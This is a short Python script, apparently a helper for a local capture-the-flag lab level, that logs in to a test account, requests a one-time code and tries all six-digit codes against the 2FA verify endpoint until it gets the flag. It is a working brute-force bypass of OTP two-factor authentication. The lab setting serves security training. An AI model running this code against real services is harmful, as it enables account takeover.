#!/usr/bin/env python3
"""
Level 6 — Brute Force Helper Script
Usage: python3 bruteforce_level6.py user@lab.com
"""
import requests
import sys
import itertools

BASE = "http://localhost:3000"
SESSION = requests.Session()

def login(email: str, password: str = "password") -> bool:
    r = SESSION.post(f"{BASE}/api/auth/login", json={"email": email, "password": password})
    data = r.json()
    print(f"[+] Login: {data}")
    return data.get("success", False)

def send_otp(email: str) -> None:
    r = SESSION.post(f"{BASE}/api/2fa/level6/send", json={"email": email})
    print(f"[+] OTP sent: {r.json()}")

def try_otp(email: str, code: str) -> dict:
    r = SESSION.post(f"{BASE}/api/2fa/level6/verify",
                     json={"email": email, "code": code},
                     timeout=5)
    return r.json()

def bruteforce(email: str, start: int = 0, end: int = 999999) -> None:
    print(f"[*] Starting brute force: {start:06d} → {end:06d}")
    print(f"[*] Target: {email}")
    print(f"[*] Total codes: {end - start + 1:,}")
    print("[*] Press Ctrl+C to stop\n")

    for i in range(start, end + 1):
        code = f"{i:06d}"
        result = try_otp(email, code)

        if i % 1000 == 0:
            print(f"[~] Progress: {code} ({i/(end-start+1)*100:.1f}%)")

        if result.get("success"):
            print(f"\n[!] SUCCESS! Code: {code}")
            print(f"[!] FLAG: {result.get('flag')}")
            return

    print("\n[-] Brute force completed — no match found.")

if __name__ == "__main__":
    email = sys.argv[1] if len(sys.argv) > 1 else "user@lab.com"

    # Login first
    login(email)

    # Request OTP
    send_otp(email)

    # Brute force
    bruteforce(email)
